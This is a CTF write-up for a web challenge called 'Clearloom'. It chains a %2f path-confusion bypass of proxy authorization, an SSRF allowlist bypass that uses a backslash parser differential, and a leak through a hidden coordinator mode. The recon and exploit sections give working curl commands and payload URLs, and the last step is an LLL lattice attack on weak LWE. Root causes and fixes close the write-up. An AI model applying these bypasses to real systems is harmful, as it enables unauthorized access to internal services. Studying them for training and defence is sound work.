# Clearloom — CTF Write-up

**Category:** Web exploitation (+ a lattice/crypto finisher)
**Target:** `http://136.71.2.216:7000/`
**Flag:** `flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}`

---

## 1. Challenge summary

> Clearloom pools every advertiser's conversions and hands each one back a noised total. One number never leaves: the house benchmark, sealed by the coordinator and logged for the operator console only. The console sits behind the same front door as everything else, and that door is too forgiving. Get the benchmark. The network gets you most of the way. The seal you open yourself.

Clearloom is an advertising "clean room." Advertisers submit encrypted conversion reports and receive differentially-private (noised) aggregates. There is also a **house benchmark** that is computed and *sealed* by an internal **coordinator** and only ever exposed to an **operator console**.

The intended solution is a chain of three bugs plus one crypto step:

| Step | Layer | Bug |
|------|-------|-----|
| 1 | Edge / reverse proxy | Path-scoped authorization bypass (`%2f` normalization differential) |
| 2 | App → coordinator | SSRF via a `urlparse` vs `requests` parser differential (allowlist bypass) |
| 3 | Coordinator | Hidden `attestation_verify` mode leaks the sealed bundle |
| 4 | Offline | LWE with ternary secret + tiny noise → LLL lattice reduction, then AEAD unseal |

---

## 2. Architecture (from the handout)

The handout (`server.py`, `validate.py`, `attest_seal.py`) describes three services:

- **App** (`:8001`) — advertiser-facing API + SPA. *"holds no attestation secret and never sees the flag."*
- **Coordinator** (`coord:8002`) — internal service doing aggregation + DP noise; seals the benchmark.
- **Operator console** — behind the same edge/front door as everything else.
- An **edge/reverse proxy** at `:7000` fronts everything and enforces operator authorization **by path**.

Key code in `server.py`:

```python
# Operator attestation batch-import feature
#   Authorization for the operator area is enforced at the edge (path-scoped rule
#   guarding the operator routes); this handler requires an authenticated session.
@app.post("/api/v2/operator/attestations/import")
@require_session
def operator_import():
    ...
    ok, info = validate_registry_url(url)      # allowlist check
    ...
    result = fetch_registry(url, payload)      # server-side POST to url
```

`validate.py`:

```python
REGISTRY_ALLOWLIST = frozenset({
    "registry.clearloom-attest.example",
    "attest-registry.clearloom.example",
    "registry.privacy-sandbox-attest.example",
})

def validate_registry_url(url):
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https"): return False, "unsupported_scheme"
    host = parsed.hostname
    if host not in REGISTRY_ALLOWLIST:          # <-- allowlist on urlparse host
        return False, "target_not_allowed"
    return True, host

def fetch_registry(url, payload):
    resp = requests.post(url, json=payload, timeout=8, allow_redirects=False, ...)  # <-- requests parses host again
```

Two independent parsers look at the **same URL string**: `urlparse` for the allowlist decision, `requests`/`urllib3` for the actual connection. Any disagreement between them is an SSRF.

---

## 3. Recon

Plain registration/login flow; a fresh account has `role: advertiser`.

```bash
curl -s -X POST $B/api/v2/register -H 'Content-Type: application/json' \
     --data '{"username":"pwnXXXX","password":"password12345"}'
curl -s -X POST $B/api/v2/login -c cookies.txt -H 'Content-Type: application/json' \
     --data '{"username":"pwnXXXX","password":"password12345"}'
```

The SPA bundle shows the only operator API the UI touches is the import endpoint, which it probes purely to decide whether the operator area is "open" or "restricted":

```js
fetch('/api/v2/operator/attestations/import', {method:'POST', credentials:'include', body:'{}'})
  .then(e => t(e.status === 403 ? 'restricted' : 'open'))
```

Hitting it directly as an advertiser returns a **403 from the edge** (not the app's own error vocabulary):

```
POST /api/v2/operator/attestations/import  ->  403  {"error":"forbidden"}
```

So the edge blocks the operator path before the request reaches the app.

---

## 4. Step 1 — Edge authorization bypass ("the door is too forgiving")

The edge authorizes **by path prefix**, but the app is Flask/Werkzeug, and the two disagree on an encoded slash. Testing path-confusion variants:

```
/api/v2/operator/attestations/import        -> 403 {"error":"forbidden"}   (edge blocks)
/api/v2/%6fperator/attestations/import       -> 403 {"error":"forbidden"}   (edge decodes %6f)
/api/v2%2foperator/attestations/import       -> 400 {"error":"url_required"} (REACHES HANDLER!)
```

`/api/v2%2foperator/attestations/import`:

- **Edge** sees a literal segment `v2%2foperator` — not under `/api/v2/operator/`, so its path-scoped rule doesn't match → **no 403**.
- **Werkzeug** decodes `%2f` → `/` and routes to the real operator handler.

`url_required` is the handler's own error (`operator_import` with an empty body), confirming we're now *inside* the operator-only endpoint as a plain advertiser.

---

## 5. Step 2 — SSRF allowlist bypass (parser differential)

Now I can call the import feature, which POSTs server-side to a URL I supply, after the allowlist check. I need `urlparse(url).hostname` to be an allowed host while `requests` actually connects to `coord:8002`.

`urlparse` and `urllib3` disagree on the backslash: `urlparse` keeps `\` inside the userinfo, so the authority host is whatever follows the last `@`; `urllib3` treats `\` as an authority terminator (WHATWG-style), so the host is whatever precedes the `\`.

```python
url = r"http://coord:8002\@registry.clearloom-attest.example/aggregate"
urlparse(url).hostname          # -> 'registry.clearloom-attest.example'  (ALLOWED)
# requests connects to:         #    coord:8002   (internal!)
```

Verified live — the import returned the coordinator's JSON (a 404 from `coord`, not the app):

```json
{"registry_response":{"error":"not_found"},"status_code":404}
```

**The path pollution problem & fix.** With the backslash trick, requests always sends a path like `/@registry.clearloom-attest.example/<suffix>` (the allowed host must physically sit between the `\` and the real path for `urlparse` to still see it). That never matches a clean coordinator route.

The fix is a `/..` segment, which the coordinator's Werkzeug normalizes away:

```
requests path:  /@registry.clearloom-attest.example/../healthz   ->  normalizes to  /healthz
```

Live confirmation (coordinator `/healthz` exists but only allows GET, and we POST):

```
http://coord:8002\@registry.clearloom-attest.example/../healthz
  -> {"error":"method_not_allowed"}  status 405
```

So the general SSRF primitive for **any** coordinator path is:

```
http://coord:8002\@registry.clearloom-attest.example/../<PATH>
```

with a fully attacker-controlled POST body (the import's `payload` field).

---

## 6. Step 3 — Finding and extracting the benchmark

Enumerating coordinator routes through the SSRF:

```
/healthz    -> 405 (exists, GET-only)
/aggregate  -> 200 {"noised_total": 1, ...}
/reconcile  -> 200 (verbose!)
```

`/reconcile` self-documents a hidden mode:

```json
{
  "supported_modes": {
    "profiles": ["ledger_delta","bucket_rollup","noised_summary","dp_histogram"],
    "verbose": {
      "field": "mode",
      "mode": "attestation_verify",
      "note": "attestation verification; emits the registry attestation bundle. Not selectable via reconcile_profile."
    }
  }
}
```

Driving that mode (it then asks for a `subject`, which is `house`):

```bash
BP='/api/v2%2foperator/attestations/import'
A='registry.clearloom-attest.example'
U="http://coord:8002\\@$A/../reconcile"

curl -s --proxytunnel -x "$HTTPS_PROXY" --path-as-is -X POST "$B$BP" -b cookies.txt \
  -H 'Content-Type: application/json' \
  --data "{\"url\":\"$U\",\"payload\":{\"mode\":\"attestation_verify\",\"subject\":\"house\"}}"
```

Response contains the sealed **LWE attestation bundle** (plus an `_audit` block whose `benchmark_ref: "flag{not_here_keep_reducing}"` is a decoy):

```json
"attestation_bundle": {
  "scheme": "lwe", "n": 100, "m": 130, "q": 1048583, "e_bound": 16,
  "A": [[...130 rows x 100...]],
  "b": [...130...],
  "sealed_flag": {"ct": "...", "tag": "..."}
}
```

---

## 7. Step 4 — Opening the seal (LWE → LLL)

From `attest_seal.py`: the flag is sealed with ChaCha20-Poly1305 under a key derived from the attestation secret `s`, a **ternary** vector (`s ∈ {-1,0,1}^n`). `unseal(s, ct, tag)` returns the flag bytes or `None` if `s` is wrong (the AEAD tag is a built-in correctness oracle).

The bundle is a Learning-With-Errors instance:

```
b = A·s + e   (mod q),   s ∈ {-1,0,1}^100,   |e_i| ≤ 16,   q = 1048583,   m = 130 samples
```

The noise is tiny relative to `q` (`q ≈ 2^20`, `|e| ≤ 16`), so the target vector is the **unique shortest vector** of a Kannan-embedding lattice (dimension `n+m+1 = 231`):

```
rows  i<n :  [ e_i (identity) | A[:,i] |  0 ]     # choose s_i
rows  n+j :  [        0       | q·e_j  |  0 ]     # modular reduction
last row  :  [        0       |  -b    |  1 ]     # the shift / Kannan embedding
```

A lattice point with the last coordinate `=1` is `(s, -e, 1)`, which is far shorter than the Gaussian-heuristic length — plain **LLL** recovers it. (fpylll's default `wrapper` LLL segfaults on the large entries; `method="heuristic"` with `float_type="long double"` is stable and finishes in ~2 minutes.)

```python
from fpylll import IntegerMatrix, LLL
from attest_seal import unseal
# ... build M as above ...
LLL.reduction(M, method='heuristic', float_type='long double')
for r in range(dim):
    row = [M[r,c] for c in range(dim)]
    if abs(row[n+m]) != 1: continue
    sign = 1 if row[n+m]==1 else -1
    s = [sign*row[i] for i in range(n)]
    if any(v not in (-1,0,1) for v in s): continue
    flag = unseal(s, sealed['ct'], sealed['tag'])   # AEAD verifies s
    if flag: print(flag); break
```

Recovered ternary secret (`-`/`0`/`+`):

```
-+00--0-0++-+++-0++++0+0-000-+00000--0-0-+-0-0+0-+++0-++00+00--00-0+-+-+-0-++-+0-+0-00---0+-+-+0++--
```

`unseal` validates it against the Poly1305 tag and decrypts:

```
flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}
```

---

## 8. Root causes & fixes

1. **Edge authorizes on a path string the app parses differently.** The edge must authorize on the *normalized/decoded* path the application will actually route (decode `%2f`, collapse `..`), or enforce authz inside the app (role check), not only at the proxy. `operator_import` should verify `g.user["role"] == "operator"`, not merely `@require_session`.
2. **Two parsers, one decision.** Validating the host with `urlparse` and fetching with `requests` is a classic SSRF differential. Resolve the host once, validate the *resolved IP* against a deny-list of internal ranges, and pass that resolved target to the fetcher (pin it). Reject backslashes/userinfo. Egress should also be network-segmented so the app can't reach `coord` on arbitrary paths.
3. **Hidden/over-powerful coordinator mode.** `attestation_verify` returns the sealed secret material to anything that can reach the internal endpoint; defense-in-depth would require authenticated, audited access and not rely on network reachability alone.
4. **Crypto parameters far too weak.** Ternary secret with `|e| ≤ 16` against `q ≈ 2^20` and `n = 100` is trivially broken by LLL. Low-noise, small-secret LWE provides no security.

---

*Artifacts:* `house.json` (captured bundle), `solve4.py` (lattice solve), `flag.txt`.
